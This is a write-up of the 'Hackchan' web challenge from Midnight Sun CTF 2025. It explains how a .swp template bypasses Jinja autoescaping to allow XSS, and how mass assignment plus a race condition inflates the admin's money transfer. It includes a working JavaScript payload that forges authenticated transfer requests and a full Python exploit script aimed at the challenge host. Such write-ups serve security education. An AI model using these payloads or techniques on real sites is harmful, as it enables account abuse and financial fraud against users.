---
title: "midnightsunCTF2025-Hackchan writeup"
description: "Hackchan from Midnight Sun CTF 2025: using XSS and a race condition to change the amount the admin transfers."
createdAt: 2025-06-07T03:41:16.000Z
tags: ["CTF", "Web"]
translation: midnightsun-ctf-2025-hackchan-ko
---

This challenge is a shopping page built with Flask, with features for buying items, transferring money, and an FAQ.

## 1. XSS

```python
 case 'faq':#get
                question = request.args.get('question')
                if question:
                    user_question_tfidf = tfidf_vectorizer.transform([question])
                    cosine_similarities = linear_kernel(user_question_tfidf, tfidf_matrix).flatten()
                    most_similar_index = cosine_similarities.argsort()[-1]
                    label = faq_data[most_similar_index]['label']
                    listdir = sorted(os.listdir('templates/faq/answers'))
                    for file in listdir:
                        if label in file:
                            template = '/faq/answers/' + file
                            context['question'] = question
                            break
                    else:
                        flash('Answer not found, please contact us', 'danger')
                        template = 'faq/faq.html'
                else:
                    template = 'faq/faq.html'
```

This code finds the FAQ label most similar to my search term, and if a file name contains that label, it uses the file as the template. Among the answer files there is one named `.intermediaries.html.swp`. When Flask renders a template, `jinja2.select_autoescape` works like this:

```python
jinja2.select_autoescape(enabled_extensions=('html', 'htm', 'xml'), disabled_extensions=(), default_for_string=True, default=False)
```

By default, only html, htm, and xml are escaped, so the `.swp` file lets us get around the escaping. This makes XSS possible.

Through the XSS, we can make the admin send a POST request that transfers money to me.

## 2. Transferring a Large Amount

The admin can transfer money, but transfers of 10 won or less will never reach the goal of 999999999 won. So we need to make the admin transfer a larger amount.

When I try to make a transfer, the code handles `confirm_transaction` and `send_transaction` separately through a scheduler. So with a race condition, we can raise the amount after the transaction is confirmed but before it is sent.

```python
form_data = dict(request.form)

transaction = Transaction.update_or_create(current_user.id, form_data)
```

The keys of the argument are not restricted here. `request.form` is turned into a dict and passed in as is.

```python
@classmethod
    def update_or_create(cls, sender_id, data):
        transaction_id = data.get('transaction_id')
        data['sender_id'] = sender_id
        data['status'] = 'pending'
        if transaction_id:
            del data['status']
            existing_transaction = cls.query.get(transaction_id)
            if existing_transaction:
                if existing_transaction.sender_id == sender_id:
                    for key, value in data.items():
                        setattr(existing_transaction, key, value)
            else:
                return None
        else:
            new_transaction = cls(**data)
            db.session.add(new_transaction)

        db.session.commit()
        return existing_transaction if transaction_id else new_transaction
```

So if we pass a `transaction_id` that already exists, we can overwrite the amount with a value larger than 10 won.

```html
Do you have a press kit available that includes company logos and release templates?
<script>
async function attack() {
  const f = new URLSearchParams();
  f.append("recipient", "selenselen");
  f.append("amount", "1");
  await fetch("/?action=create-transaction", {
    method: "POST",
    headers: {
      "Content-Type": "application/x-www-form-urlencoded"
    },
    credentials: "include",
    body: f
  });

  setTimeout(async () => {
    const e = new URLSearchParams();
    e.append("recipient", "selenselen");
    e.append("transaction_id", """ + str(num) + """ );
    e.append("amount", "1000000000");
    await fetch("/?action=create-transaction", {
      method: "POST",
      headers: {
        "Content-Type": "application/x-www-form-urlencoded"
      },
      credentials: "include",
      body: e
    });
  }, 20)
}
attack();
</script>
```

This is the HTML for the XSS. It sends 1 won, then overwrites the amount with 1000000000 won 20 milliseconds later. It must not contain spaces, and it has to be URL-encoded.

## Exploit Code

```python
import requests
url="https://hackchan-mjk2mpay.ctf.pro/"
#url="http://localhost:8000/"
cookie={
    "session":""
    }
params={
    "action":"order-problem",
    "uuid":"be5e8466-5ed0-4e36-8e41-0841d4a19381"
}


num=90
attack_text=""
for i in range(40):
    attack_text+="""http://web:8000/?action=faq&question=Do%20you%20have%20a%20press%20kit%20available%20that%20includes%20company%20logos%20and%20release%20templates?<script>async%20function%20attack(){const%20f=new%20URLSearchParams();f.append("recipient","selenselen");f.append("amount","1");await%20fetch("/?action=create-transaction",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},credentials:"include",body:f});setTimeout(async()=>{const%20e=new%20URLSearchParams();e.append("recipient","selenselen");e.append("transaction_id",\""""+str(num)+"""\");e.append("amount","1000000000");await%20fetch("/?action=create-transaction",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},credentials:"include",body:e})},20)}attack();</script>\n"""
data={
    "message":attack_text,
}
print(attack_text)
result=requests.post(url,params=params,data=data,cookies=cookie)
print(result.text)
```

The exploit succeeded with this code.
